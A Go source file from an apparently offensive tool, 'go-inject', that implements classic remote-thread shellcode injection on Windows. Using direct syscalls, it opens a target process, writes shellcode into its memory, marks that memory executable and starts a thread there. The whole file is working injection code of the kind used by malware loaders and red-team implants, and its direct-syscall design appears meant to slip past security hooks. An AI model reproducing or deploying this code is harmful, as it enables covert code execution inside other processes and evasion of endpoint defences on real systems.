//go:build windows

package injector

import (
	"fmt"
	"go-inject/internal/winsys"
	"unsafe"
)

// injectCRT performs Classic Remote Thread injection:
//  1. Open target process (NtOpenProcess, direct syscall)
//  2. Allocate RW memory, write shellcode, flip to RX
//  3. Spawn a thread at the shellcode address (NtCreateThreadEx, direct syscall)
//  4. Wait for thread completion
func injectCRT(sc []byte, opts Options) error {
	hProc, err := openTarget(opts.PID)
	if err != nil {
		return err
	}
	defer closeHandle(hProc)

	addr, err := allocWriteProtect(hProc, sc)
	zero(sc)
	if err != nil {
		return err
	}

	var thread uintptr
	st := winsys.DoSyscall(winsys.SSNNtCreateThreadEx,
		uintptr(unsafe.Pointer(&thread)),
		0x1FFFFF, // THREAD_ALL_ACCESS
		0,
		hProc,
		addr, // StartRoutine
		0,    // Argument
		0,    // CreateFlags — start immediately
		0, 0, 0, 0)
	if st != 0 || thread == 0 {
		return fmt.Errorf("NtCreateThreadEx: 0x%08x", st)
	}

	winsys.DoSyscall(winsys.SSNNtWaitForSingleObject,
		thread, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0)
	closeHandle(thread)
	return nil
}
